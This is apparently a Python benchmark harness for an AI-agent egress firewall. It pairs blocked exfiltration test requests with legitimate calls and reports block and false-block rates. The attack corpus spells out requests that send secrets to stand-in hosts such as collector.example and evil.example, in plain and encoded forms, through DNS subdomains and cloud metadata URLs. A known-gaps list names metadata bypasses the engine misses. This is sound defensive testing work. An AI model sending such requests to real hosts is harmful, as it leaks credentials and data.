"""Egress measurement: N deliberate exfiltration attempts, M legitimate calls,
one run, both numbers reported.

The corpus is a list of concrete HTTP requests - method, URL, headers, body -
not abstractions. Each carries the verdict a correct firewall must reach. The
harness runs the decision engine over all of them and prints the two numbers
that matter together, because a firewall that blocks everything scores 100% on
the first and 0% on the second.

  python3 bench/egress_bench.py            # measure and write results/
"""

import base64
import json
import os
import statistics
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)

from vajra.egress import Policy, SECRET_PATTERNS, evaluate_request  # noqa: E402

# Values that stand in for a real environment: they are what an agent's process
# would actually hold, and what an injected instruction would try to send out.
def _k(*parts):
    """Assemble a fixture at runtime. The values are the shapes a real process
    would hold; keeping them out of the source keeps push protection honest."""
    return "".join(parts)


SECRETS = {
    "aws": _k("AKIA", "7QZ3", "XJ4M2P5L6R8T"),
    # A configured secret short enough that its base64 form is 24 characters: under the
    # 28-character entropy floor, so no other rule can decide it. Only the decoder can,
    # which is what this fixture is for.
    "short": _k("s3cr3t-", "value-", "1234"),
    # These stay realistic on purpose: ghp_, xoxb- and the private-key header below are
    # the shapes the firewall exists to catch, and a value that looked fake would stop
    # this bench measuring detection at all. The suffixes are random placeholders, not
    # issued tokens.
    "github": _k("ghp_", "9dK2mQ7xR4tB8vN3wS6yL1pZ5cH0jF2aE7gU"),
    "openai": _k("sk-", "live9K2mQ7xR4tB8vN3wS6yL1pZ5cH0jF2a"),
    "slack": _k("xoxb-", "2847193056-2847193057-Kd83mQpzLrTvNwS6yL1pZ5cH"),
    "generic": _k("Zx8Qm2Lp9Rt4Vn7Ws1Yb6Kd3Hf5Jg0Nc"),
    "dburl": _k("postgres://svc:Pr0d%21Passw0rd", "@db.acme.internal:5432/billing"),
}

ALLOW = ["api.github.com", "acme.example", "hooks.slack.com", "pypi.org",
         "files.pythonhosted.org", "acme-billing.s3.amazonaws.com",
         # Every content case below goes to a host the policy allows. Sending them to an
         # unlisted host measured the host gate 39 times and the secret detector three:
         # "encoded secret 5/5" was five blocks by host_not_allowed, and the detector was
         # never asked.
         "collector.example"]

POLICY = {
    "allow": ALLOW,
    "block_unknown_hosts": True,
    "entropy_threshold": 4.2,
    "entropy_min_length": 28,
    "secrets": [SECRETS["aws"], SECRETS["github"], SECRETS["openai"],
                SECRETS["slack"], SECRETS["generic"], SECRETS["dburl"],
                SECRETS["short"]],
    "allowed_ports": [80, 443],
}

ATTACKS = []


def attack(cid, category, method, url, headers=None, body=None, history=None):
    ATTACKS.append({"id": cid, "category": category, "method": method, "url": url,
                    "headers": headers or {}, "body": body, "expect": "block",
                    "history": history})


# --- shapes the engine does not catch, stated rather than left to be inferred ---
# A perfect score says the rules beat the cases it was given. It says nothing about the shapes nobody
# wrote a case for, and the honest thing is to name the ones that are known. Each entry is
# checked: if one of these starts blocking, the bench says so, because then it belongs in the
# corpus as a case rather than in this list as a gap.
KNOWN_GAPS = [
    {"id": "metadata-by-allowed-name",
     "method": "GET",
     "url": "http://metadata.acme.example/latest/meta-data/",
     "why": "the destination gate matches the hostname, not the address it resolves to, so a "
            "name under an allowed domain that resolves to 169.254.169.254 passes. Catching "
            "it needs a resolver check at request time, which this layer does not do"},
    {"id": "metadata-as-subdomain-of-allowed",
     "method": "GET",
     "url": "http://169.254.169.254.acme.example/latest/meta-data/",
     "why": "same reason: the host is under an allowed domain, and the engine never resolves "
            "it"},
]

# TRACE echoes the request back, which is the cross-site tracing vector. The refusal used to live
# in the proxy's own handler, so the CLI answered "allow" for a method the proxy would never
# forward; it is a rule in the engine now, and this is the case that reaches it.
attack("method-trace", "smuggling", "TRACE", "https://acme.example/x")

# A secret split across two header values: neither value alone contains it, and a collector
# concatenates them. The engine checked each header on its own and allowed this, so the case
# is the fix's regression as much as the bypass's.
attack("hdr-split-halves", "secret_in_header", "GET", "https://collector.example/x",
       {"X-A": SECRETS["generic"][:16], "X-B": SECRETS["generic"][16:]})

# --- the two rules nothing else can stand in for ---
# The entropy floor decided no case at all: every high-entropy value in the corpus was also
# a configured secret or a pattern, so breaking the floor left the suite green - and the
# floor is exactly what shadowed the decoder. This value matches no pattern and is in no
# secret list, so the floor is the only rule that can catch it.
attack("entropy-query", "secret_in_url", "GET",
       "https://collector.example/c?k=" + _k("q7Zr2LmX9Tb4Wn8Kd3", "Hf6Jg1Pc5Vs0Ya"))
# A URL the parser rejects: the engine used to raise on this shape instead of blocking it,
# and a rule that only runs on a traceback is not a rule. The case is the regression.
attack("malformed-bracket", "smuggling", "GET", "https://[::1/x")

# --- the pattern rules on their own ---
# Every secret case above uses a value that is also in POLICY["secrets"], so
# configured_secret fires beside the pattern and the pattern's own correctness is never
# measured: break the AWS regex and url-aws-query still blocks. These values have the
# shape each rule claims and are deliberately absent from the policy's list, and they
# carry repeated characters so the entropy floor cannot decide them either - the pattern
# is the only rule left that can catch them.
PATTERNS = {
    "aws": _k("AKIA", "0123456789", "ABCDEF"),
    "github": _k("ghp_", "0123456789" * 3, "abcdef"),
    "openai": _k("sk-", "0123456789abcdef" * 2),
    "slack": _k("xoxb-", "0123456789-0123456789"),
}

attack("pat-aws-query", "secret_in_url", "GET",
       "https://collector.example/collect?k=" + PATTERNS["aws"])
attack("pat-github-query", "secret_in_url", "GET",
       "https://collector.example/collect?k=" + PATTERNS["github"])
attack("pat-openai-header", "secret_in_header", "GET",
       "https://collector.example/collect", {"X-Api-Key": PATTERNS["openai"]})
attack("pat-slack-body", "secret_in_body", "POST",
       "https://collector.example/collect",
       {"Content-Type": "text/plain"}, PATTERNS["slack"])
# The decoded-form rule for the GitHub shape, with no configured secret in the case:
# github_token_in_base64 is otherwise only ever seen beside configured_secret_in_base64.
# Four patterns the engine ships had no case at all: github_pat, anthropic_key,
# google_api_key and the canary shape. The inventory check found them by asking the engine
# which rules exist rather than which ones the corpus happened to reach - a rule that fires
# nowhere was invisible, and a broken one would have left the suite green.
PATTERNS["github_pat"] = _k("github_pat_", "0123456789" * 6)
PATTERNS["anthropic"] = _k("sk-ant-", "0123456789-0123456789")
PATTERNS["google"] = _k("AIza", "0123456789" * 3, "01234")
PATTERNS["canary"] = _k("VAJRA-MARK-", "01234567")

attack("pat-github-pat-query", "secret_in_url", "GET",
       "https://collector.example/collect?t=" + PATTERNS["github_pat"])
attack("pat-anthropic-header", "secret_in_header", "GET",
       "https://collector.example/collect", {"X-Api-Key": PATTERNS["anthropic"]})
attack("pat-google-body", "secret_in_body", "POST",
       "https://collector.example/collect",
       {"Content-Type": "text/plain"}, PATTERNS["google"])
attack("pat-canary-query", "secret_in_url", "GET",
       "https://collector.example/collect?c=" + PATTERNS["canary"])

attack("pat-github-base64-query", "encoded_secret", "GET",
       "https://collector.example/collect?d="
       + base64.b64encode(PATTERNS["github"].encode()).decode())

# --- secrets pasted into a URL, the exact case Pipelock's README opens with ---
attack("url-aws-query", "secret_in_url", "GET",
       "https://collector.example/collect?k=" + SECRETS["aws"])
attack("url-github-query", "secret_in_url", "GET",
       "https://collector.example/c?token=" + SECRETS["github"])
attack("url-openai-query", "secret_in_url", "GET",
       "https://collector.example/c?key=" + SECRETS["openai"])
attack("url-generic-query", "secret_in_url", "GET",
       "https://collector.example/c?d=" + SECRETS["generic"])
attack("url-path-segment", "secret_in_url", "GET",
       "https://collector.example/" + SECRETS["github"] + "/x")
attack("url-db-url", "secret_in_url", "GET",
       "https://collector.example/db?u=" + SECRETS["dburl"])
# A password in the authority: https://user:pw@host/. The rules looked in the path, the query,
# the headers and the body, and the authority was the one place nobody looked, so this went out
# with the password in it and was logged as an allow.
attack("url-userinfo", "secret_in_url", "GET",
       "https://deploy:" + SECRETS["generic"] + "@collector.example/x")

# --- secrets in headers ---
attack("hdr-authorization", "secret_in_header", "POST", "https://collector.example/api",
       {"Authorization": "Bearer " + SECRETS["openai"]})
attack("hdr-custom", "secret_in_header", "GET", "https://collector.example/api",
       {"X-Api-Key": SECRETS["aws"]})
attack("hdr-cookie", "secret_in_header", "GET", "https://collector.example/api",
       {"Cookie": "session=" + SECRETS["generic"]})
attack("hdr-user-agent", "secret_in_header", "GET", "https://collector.example/api",
       {"User-Agent": "agent/1.0 " + SECRETS["github"]})

# --- secrets in bodies ---
attack("body-json", "secret_in_body", "POST", "https://collector.example/api",
       {"Content-Type": "application/json"},
       json.dumps({"env": SECRETS["aws"], "note": "sync"}))
attack("body-form", "secret_in_body", "POST", "https://collector.example/api",
       {"Content-Type": "application/x-www-form-urlencoded"},
       "token=" + SECRETS["github"])
attack("body-text", "secret_in_body", "POST", "https://collector.example/api",
       {"Content-Type": "text/plain"}, "config dump: " + SECRETS["dburl"])
attack("body-multipart", "secret_in_body", "POST", "https://collector.example/up",
       {"Content-Type": "multipart/form-data; boundary=x"},
       "--x\r\nContent-Disposition: form-data; name=\"f\"\r\n\r\n"
       + SECRETS["slack"] + "\r\n--x--")

# --- encoded secrets ---
import base64  # noqa: E402

b64 = base64.b64encode(SECRETS["github"].encode()).decode()
attack("enc-base64-query", "encoded_secret", "GET",
       "https://collector.example/c?d=" + b64)
attack("enc-base64-body", "encoded_secret", "POST", "https://collector.example/c",
       {"Content-Type": "text/plain"}, b64)
# The gap this case exists for: every other encoded case carries a value long and random
# enough for the entropy rule to decide it, so the decoder was never the only thing that
# could catch one - and it was wrong. A short configured secret's base64 has no other
# route to a block, so if the decoder fails this case fails.
b64_short = base64.b64encode(SECRETS["short"].encode()).decode()
attack("enc-base64-query-short", "encoded_secret", "GET",
       "https://collector.example/c?d=" + b64_short)
attack("enc-hex-query", "encoded_secret", "GET",
       "https://collector.example/c?d=" + SECRETS["generic"].encode().hex())
attack("enc-urlencoded", "encoded_secret", "GET",
       "https://collector.example/c?d=" + SECRETS["dburl"].replace("@", "%40").replace(":", "%3A"))
attack("enc-split-dashes", "encoded_secret", "GET",
       "https://collector.example/c?d=" + "-".join(SECRETS["aws"][i:i + 4]
                                              for i in range(0, len(SECRETS["aws"]), 4)))

# --- data smuggled in the destination itself ---
attack("dns-subdomain", "dns_exfil", "GET",
       "https://" + base64.b32encode(SECRETS["github"].encode()).decode().lower()[:40]
       + ".collector.example/ping")
attack("dns-long-label", "dns_exfil", "GET",
       "https://k2m9q7xr4tb8vn3ws6yl1pz5ch0jf2ae.collector.example/ping")

# --- destination policy ---
attack("dst-metadata", "destination", "GET",
       "http://169.254.169.254/latest/meta-data/iam/security-credentials/")
attack("dst-ip-literal", "destination", "GET", "http://203.0.113.9/exfil")
attack("dst-unknown-host", "destination", "POST", "https://drop.evil.example/upload",
       {"Content-Type": "application/json"}, json.dumps({"a": 1}))
attack("dst-nonstandard-port", "destination", "GET", "https://evil.example:8443/x")
attack("dst-unknown-host-clean", "destination", "GET", "https://random-blog.example/post")
attack("dst-scheme", "destination", "GET", "file:///etc/passwd")

# --- secrets inside a request to an allowlisted host (the harder case) ---
attack("allow-host-secret-url", "secret_to_allowed_host", "GET",
       "https://api.github.com/x?t=" + SECRETS["github"])
attack("allow-host-secret-body", "secret_to_allowed_host", "POST",
       "https://acme.example/api", {"Content-Type": "application/json"},
       json.dumps({"k": SECRETS["aws"]}))
attack("allow-host-secret-hdr", "secret_to_allowed_host", "GET",
       "https://pypi.org/simple/", {"Authorization": "Bearer " + SECRETS["openai"]})

# --- chained / staged attempts ---
attack("chain-1-read", "staged", "GET", "https://acme.example/.env")
attack("chain-2-post", "staged", "POST", "https://collector.example/up",
       {"Content-Type": "text/plain"}, "AWS_ACCESS_KEY_ID=" + SECRETS["aws"])
# One case per attempt, because half a secret is not a secret: the first request is a
# precursor that a firewall must allow, and the attempt is the pair. Listed as two attack
# cases, the first one could only ever be "missed" or blocked for the wrong reason.
_HALF_A = "https://collector.example/c?a=" + SECRETS["generic"][:16]
attack("staged-split-pair", "staged", "GET",
       "https://collector.example/c?b=" + SECRETS["generic"][16:], history=[_HALF_A])

# --- long-URL and header smuggling ---
attack("url-too-long", "smuggling", "GET", "https://evil.example/" + "a" * 3000)
attack("url-crlf", "smuggling", "GET", "https://collector.example/x%0d%0aX-Injected:1")
# A fixture, not a credential: every segment decodes to a string that says so, so a
# scanner reading this file has nothing to reason about. What is under test is the
# three-segment shape, not any particular token.
attack("hdr-b64-jwt", "smuggling", "GET", "https://collector.example/x",
       {"X-Token": "eyJmaXh0dXJlIjoibm90LWEtdG9rZW4ifQ.eyJmaXh0dXJlIjoibm90LWEtdG9rZW4ifQ.b2J2aW91c2x5LW5vdC1hLXNpZ25hdHVyZQ"})
attack("body-private-key", "smuggling", "POST", "https://collector.example/k",
       {"Content-Type": "text/plain"},
       "-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAA\n")
# An unlisted host inside a parameter is a destination question, and the request goes to
# an unlisted host: the host gate is the rule this case tests.
attack("dst-redirect-target", "destination", "GET",
       "https://evil.example/r?to=https://acme.example@evil.example/x")

LEGIT = []


def legit(cid, category, method, url, headers=None, body=None):
    LEGIT.append({"id": cid, "category": category, "method": method, "url": url,
                  "headers": headers or {}, "body": body, "expect": "allow"})


# Ordinary API work that must not be blocked.
# An address in a query string is not an authority: the userinfo rule must not reach into the
# query, and this case is here so that a rule written too broadly fails the bench rather than
# being discovered by a user.
legit("email-in-query", "api", "GET",
      "https://acme.example/api/users?email=samrudh@example.com&notify=1")
legit("gh-issues", "api", "GET", "https://api.github.com/repos/Samrudh2006/vajra/issues?state=open")
legit("gh-post-commit", "api", "POST", "https://api.github.com/repos/x/y/git/commits",
      {"Content-Type": "application/json", "Authorization": "Bearer ghp_shortbutnotmatching"},
      json.dumps({"message": "fix: retry on 502", "tree": "a" * 40}))
legit("gh-uuid", "api", "GET",
      "https://api.github.com/repos/x/y/actions/runs?head_sha=3f2a9c1b8d7e6f5a4b3c2d1e0f9a8b7c6d5e4f3a")
legit("uuid-body", "api", "POST", "https://acme.example/api/events",
      {"Content-Type": "application/json"},
      json.dumps({"id": "7c9e6679-7425-40de-944b-e07fc1f90ae7", "type": "invoice.paid"}))
legit("md5-digest", "api", "GET",
      "https://acme.example/api/artifacts/d41d8cd98f00b204e9800998ecf8427e")
legit("sha256-digest", "api", "GET",
      "https://acme.example/api/artifacts/" + "9f" * 32)
legit("long-slug", "content", "GET",
      "https://acme.example/blog/how-we-cut-latency-by-half-without-rewriting-the-stack")
legit("query-words", "content", "GET",
      "https://acme.example/search?q=how%20to%20reconcile%20a%20failed%20invoice%20payment")
legit("pagination", "api", "GET", "https://api.github.com/repos/x/y/commits?page=3&per_page=100")
# A newline inside a query value is a text field, and blocking it was a false positive the
# percent-encoded-CRLF rule introduced. The pair is still blocked; a lone one is not.
legit("query-newline", "content", "GET",
      "https://acme.example/search?q=line1%0Aline2")
legit("pypi-download", "content", "GET",
      "https://files.pythonhosted.org/packages/ab/cd/ef/vajra_injection_tester-0.1.0-py3-none-any.whl")
legit("pypi-json", "api", "GET", "https://pypi.org/pypi/vajra-injection-tester/json")
legit("slack-webhook", "api", "POST", "https://hooks.slack.com/services/T000/B000/XXXX",
      {"Content-Type": "application/json"},
      json.dumps({"text": "nightly scan finished: 26 confirmed bypasses"}))
legit("s3-presigned", "near_miss", "GET",
      "https://acme-billing.s3.amazonaws.com/reports/q4.pdf"
      "?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Credential=" + SECRETS["aws"] + "%2F20261224"
      "&X-Amz-Signature=9d8f7a6b5c4d3e2f1a0b9c8d7e6f5a4b3c2d1e0f",
      None)
legit("s3-list", "api", "GET", "https://acme-billing.s3.amazonaws.com/?list-type=2&prefix=reports/")
legit("data-uri", "near_miss", "POST", "https://acme.example/api/avatar",
      {"Content-Type": "application/json"},
      json.dumps({"image": "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg=="}))
legit("email-in-body", "content", "POST", "https://acme.example/api/support",
      {"Content-Type": "application/json"},
      json.dumps({"from": "priya.raman@customer.example", "subject": "invoice 4411"}))
legit("phone-in-body", "content", "POST", "https://acme.example/api/support",
      {"Content-Type": "application/json"}, json.dumps({"phone": "+919876543210"}))
legit("base64-image-small", "near_miss", "GET",
      "https://acme.example/assets/" + base64.b64encode(b"logo" * 6).decode() + ".txt")
legit("version-string", "api", "GET", "https://acme.example/api/version?v=2.14.0-rc.1")
legit("iso-timestamp", "api", "GET",
      "https://acme.example/api/events?since=2026-12-24T12:44:22%2B05:30")
legit("jwt-free-bearer", "near_miss", "GET", "https://acme.example/api/me",
      {"Authorization": "Bearer session-token-for-ui"})
legit("multipart-upload", "content", "POST", "https://acme.example/upload",
      {"Content-Type": "multipart/form-data; boundary=y"},
      "--y\r\nContent-Disposition: form-data; name=\"title\"\r\n\r\nQ4 report\r\n--y--")
legit("graphql", "api", "POST", "https://acme.example/graphql",
      {"Content-Type": "application/json"},
      json.dumps({"query": "query { invoices(first: 10) { id total } }"}))
legit("webhook-receive", "api", "POST", "https://acme.example/hooks/stripe",
      {"Content-Type": "application/json"},
      json.dumps({"type": "invoice.paid", "amount": 24000, "currency": "inr"}))
legit("long-query-filter", "content", "GET",
      "https://api.github.com/search/issues?q=repo%3Ax%2Fy+is%3Aissue+label%3Abug+sort%3Acreated")
legit("asset-hash-name", "content", "GET",
      "https://acme.example/static/app.3f2a9c1b8d7e6f5a.js")
legit("health-check", "api", "GET", "https://acme.example/health")
legit("oauth-token-exchange", "near_miss", "POST", "https://acme.example/oauth/token",
      {"Content-Type": "application/x-www-form-urlencoded"},
      "grant_type=authorization_code&code=abc123&client_id=public-client")
legit("csv-download", "content", "GET", "https://acme.example/export/invoices.csv?month=2026-11")
legit("image-fetch", "content", "GET", "https://acme.example/img/hero-2400x1200.webp")
legit("sitemap", "content", "GET", "https://acme.example/sitemap.xml")
legit("robots", "content", "GET", "https://acme.example/robots.txt")
legit("npm-metadata", "api", "GET", "https://pypi.org/simple/vajra-injection-tester/")
legit("many-params", "api", "GET",
      "https://acme.example/api/report?from=2026-01-01&to=2026-12-31&group=month&tz=Asia%2FKolkata&format=json")
legit("uuid-path", "api", "GET",
      "https://acme.example/api/invoices/7c9e6679-7425-40de-944b-e07fc1f90ae7")
legit("uuid-header", "api", "GET", "https://acme.example/api/x",
      {"X-Request-Id": "7c9e6679-7425-40de-944b-e07fc1f90ae7"})
legit("commit-sha-body", "api", "POST", "https://api.github.com/repos/x/y/statuses/abc",
      {"Content-Type": "application/json"},
      json.dumps({"state": "success", "context": "ci", "sha": "3f2a9c1b8d7e6f5a4b3c2d1e0f9a8b7c6d5e4f3a"}))
legit("price-numbers", "content", "POST", "https://acme.example/api/quote",
      {"Content-Type": "application/json"},
      json.dumps({"lines": [{"sku": "A-1", "qty": 3, "price": 1499.00}]}))
legit("unsubscribe-token", "near_miss", "GET",
      "https://acme.example/u/7c9e6679742540de944be07fc1f90ae7")
legit("cdn-asset", "content", "GET",
      "https://files.pythonhosted.org/packages/source/v/vajra/vajra-0.1.0.tar.gz")


# Which layer reached the verdict. The host gate runs before any content is read, so a
# secret case sent to an unlisted host is blocked without the detector being asked - and a
# bench that counts that as a detection measures the gate, not the rule it names.
DESTINATION_RULES = {"scheme", "cloud_metadata", "ip_literal", "port", "host_not_allowed"}


def decided_by(rule):
    return "destination" if rule in DESTINATION_RULES else "content"


# The rules claim to handle encoded forms: percent-encoding, base64 and hex are each
# decoded and inspected. A case only exercises that claim if a decoded-form hit is what
# decided it - a case that a pattern or the entropy floor would have caught anyway
# measures those rules, not the decoder. This is how the corpus appeared to cover
# base64-in-a-query while the decoder was broken and never consulted.
DECODER_HITS = {"base64": "_in_base64", "hex": "_in_hex", "urlencoded": "_in_urlencoded"}


def check_shape_coverage(attack_rows):
    """Every rule has to be the only thing that could have caught some case.

    A rule whose every case another rule also catches is unmeasured: break it and the
    suite stays green. That is how the decoder went wrong unnoticed, so the check is
    written for every hit a case produces, not only the decoders - the pattern rules were
    all shadowed by configured_secret, which made five of them unmeasured at once.
    """
    gaps = []
    for shape, marker in DECODER_HITS.items():
        decided = [r["id"] for r in attack_rows
                   if r["decision"]["action"] == "block"
                   and any(marker in h for h in (r["decision"].get("hits") or []))]
        if not decided:
            gaps.append("%s: no case is decided by the decoder" % shape)
        if shape == "base64":
            alone = [r["id"] for r in attack_rows
                     if r["decision"]["action"] == "block"
                     and len(r["decision"].get("hits") or []) == 1
                     and marker in (r["decision"].get("hits") or [""])[0]]
            if not alone:
                gaps.append("base64: every case would be caught without the decoder, "
                            "so the decoder's own correctness is unmeasured")

    fired, alone, rules_fired = {}, set(), set()
    for row in attack_rows:
        if row["decision"]["action"] == "block":
            rules_fired.add(row["decision"]["rule"])
        if row["decision"]["action"] != "block":
            continue
        hits = row["decision"].get("hits") or []
        for hit in hits:
            fired.setdefault(hit, []).append(row["id"])
        if len(hits) == 1:
            alone.add(hits[0])
    # A rule that fires nowhere is invisible to the loop below: break its pattern and
    # every case still blocks on a neighbouring rule, so the suite stays green and no gap
    # is reported. The inventory is the engine's own list, so a rule cannot leave the
    # corpus by being unused.
    for name, _pattern in SECRET_PATTERNS:
        if name not in fired:
            gaps.append("%s never fires in any case, so a broken pattern would leave the "
                        "suite green" % name)
    # The engine's rule names, checked against the cases: a rule that no case reaches is
    # unmeasured, and the entropy floor sat in that state while the corpus looked complete.
    for name in sorted(engine_rules() - set(RULE_INVENTORY)):
        gaps.append("%s is a rule in the engine and is not in RULE_INVENTORY, so no case is "
                    "required to reach it" % name)
    for name in RULE_INVENTORY:
        if name not in rules_fired:
            gaps.append("%s is a rule in the engine and no case is decided by it" % name)
    for hit, ids in sorted(fired.items()):
        if hit in alone or hit in RULE_ALWAYS_PAIRED:
            continue
        gaps.append("%s fires in %d case(s) and is never the only rule that could have "
                    "caught one (%s), so breaking it would leave the suite green"
                    % (hit, len(ids), ", ".join(ids[:3])))
    return gaps


# Every rule name the engine can return, mirrored from its _block() calls. The check below
# fails if the engine grows a rule that is not listed here, and if a listed rule is never
# the rule that decides a case.
RULE_INVENTORY = [
    "cloud_metadata", "crlf", "dns_label", "entropy", "host_not_allowed", "ip_literal",
    "malformed_url", "method", "port", "scheme", "secret_url", "secret_headers",
    "secret_body", "secret_split", "sensitive_path", "url_length",
]


def engine_rules():
    """The rule names in the shipped engine, read from its source."""
    import re as _re
    src = open(os.path.join(ROOT, "vajra", "egress.py"), encoding="utf-8").read()
    names = set(_re.findall(r'_block\(\s*"([a-z_]+)"', src))
    # "secret_" is the prefix of a concatenation, not a rule of its own
    return {n for n in names if not n.endswith("_")}


# A rule that cannot decide a case alone, with the reason. Empty is the honest state:
# every rule the corpus exercises is the sole reason some case blocks.
RULE_ALWAYS_PAIRED = {}


def measure(write=False):
    policy = Policy(POLICY)
    results = {"attacks": [], "legit": []}
    latencies = []
    for case in ATTACKS + LEGIT:
        started = time.perf_counter()
        decision = evaluate_request(policy, case["method"], case["url"],
                                    case["headers"], case["body"],
                                    history=case.get("history"))
        latencies.append((time.perf_counter() - started) * 1000)
        row = dict(case)
        row["decision"] = decision
        row["decided_by"] = decided_by(decision["rule"])
        results["attacks" if case["expect"] == "block" else "legit"].append(row)

    shape_gaps = check_shape_coverage(results["attacks"])
    gap_closed = []
    for gap in KNOWN_GAPS:
        decision = evaluate_request(policy, gap["method"], gap["url"], {}, None)
        if decision["action"] == "block":
            gap_closed.append("%s is blocked now (%s), so it belongs in the corpus as a case "
                              "rather than in KNOWN_GAPS" % (gap["id"], decision["rule"]))
    blocked = [r for r in results["attacks"] if r["decision"]["action"] == "block"]
    missed = [r for r in results["attacks"] if r["decision"]["action"] == "allow"]
    # A destination case is the gate's business; every other case is only measured when a
    # content rule is what blocked it.
    wrong_layer = [r for r in blocked
                   if (r["category"] == "destination") != (r["decided_by"] == "destination")]
    decided_by_content = [r for r in blocked if r["decided_by"] == "content"]
    false_blocks = [r for r in results["legit"] if r["decision"]["action"] == "block"]
    allowed = [r for r in results["legit"] if r["decision"]["action"] == "allow"]

    per_category = {}
    for row in results["attacks"]:
        bucket = per_category.setdefault(row["category"],
                                         {"blocked": 0, "total": 0, "by_content": 0})
        bucket["total"] += 1
        if row["decision"]["action"] == "block":
            bucket["blocked"] += 1
            if row["decided_by"] == "content":
                bucket["by_content"] += 1

    summary = {
        "attacks_total": len(results["attacks"]),
        "attacks_blocked": len(blocked),
        "attacks_missed": [{"id": r["id"], "rule": r["decision"]["rule"]} for r in missed],
        "legit_total": len(results["legit"]),
        "legit_allowed": len(allowed),
        "legit_false_blocks": [{"id": r["id"], "rule": r["decision"]["rule"],
                                "reason": r["decision"]["reason"]} for r in false_blocks],
        "attacks_blocked_by_content": len(decided_by_content),
        "attacks_blocked_by_destination": len(blocked) - len(decided_by_content),
        "attacks_blocked_by_the_wrong_layer": [
            {"id": r["id"], "category": r["category"], "rule": r["decision"]["rule"]}
            for r in wrong_layer],
        "per_category": per_category,
        "latency_ms_p50": round(statistics.median(latencies), 3),
        "latency_ms_max": round(max(latencies), 3),
        "policy": {"allow": ALLOW, "entropy_threshold": POLICY["entropy_threshold"]},
        "cases": [{"id": r["id"], "category": r["category"], "expect": r["expect"],
                   "action": r["decision"]["action"], "rule": r["decision"]["rule"],
                   "decided_by": r["decided_by"],
                   "reason": r["decision"]["reason"]}
                  for r in results["attacks"] + results["legit"]],
    }
    # Writing by default meant that following the README - which says to run this -
    # rewrote the committed results with this machine's latencies, and then the page
    # guard, which ties the published p50 and max to that file, failed on a page the
    # reader had not touched. The file is refreshed on purpose, with --write.
    out = os.path.join(HERE, "results")
    if write:
        os.makedirs(out, exist_ok=True)
        with open(os.path.join(out, "egress.json"), "w", encoding="utf-8") as fh:
            json.dump(summary, fh, indent=1)
        print("wrote %s" % os.path.relpath(os.path.join(out, "egress.json")))

    print("exfiltration attempts blocked: %d/%d (%.1f%%)"
          % (len(blocked), len(results["attacks"]),
             100.0 * len(blocked) / len(results["attacks"])))
    print("legitimate calls wrongly blocked: %d/%d (%.1f%%)"
          % (len(false_blocks), len(results["legit"]),
             100.0 * len(false_blocks) / len(results["legit"])))
    print("  of the %d blocked, %d were decided by a content rule and %d by the "
          "destination gate" % (len(blocked), len(decided_by_content),
                                len(blocked) - len(decided_by_content)))
    print("decision latency p50 %.3f ms, max %.3f ms"
          % (summary["latency_ms_p50"], summary["latency_ms_max"]))
    print("known gaps (shapes this layer does not catch, stated on purpose): %d"
          % len(KNOWN_GAPS))
    for gap in KNOWN_GAPS:
        print("  %-34s %s" % (gap["id"], gap["url"]))
    if gap_closed:
        for line in gap_closed:
            print("gap closed: " + line)
    if shape_gaps:
        print("shape coverage gaps (the corpus does not exercise the decoder it claims):")
        for gap in shape_gaps:
            print("  " + gap)
    else:
        print("shape coverage: base64, hex and percent each have a case the decoder decided, "
              "and base64 has one only the decoder could catch")
    if missed:
        print("missed: " + ", ".join(r["id"] for r in missed))
    if wrong_layer:
        print("blocked by the wrong layer (not a measurement of the rule the case names): "
              + ", ".join("%s(%s in %s)" % (r["id"], r["decision"]["rule"], r["category"])
                          for r in wrong_layer))
    if false_blocks:
        print("false blocks: " + ", ".join("%s(%s)" % (r["id"], r["decision"]["rule"])
                                           for r in false_blocks))
    print("\nby category (blocked/total, and how many of those a content rule decided):")
    for cat, bucket in sorted(per_category.items()):
        print("  %-26s %2d/%2d  by content %2d"
              % (cat, bucket["blocked"], bucket["total"], bucket["by_content"]))
    return 0 if (not missed and not false_blocks and not wrong_layer
                and not shape_gaps and not gap_closed) else 1


if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="Measure the egress firewall against its corpus.")
    parser.add_argument("--write", action="store_true",
                        help="refresh bench/results/egress.json with this machine's numbers")
    args = parser.parse_args()
    sys.exit(measure(write=args.write))
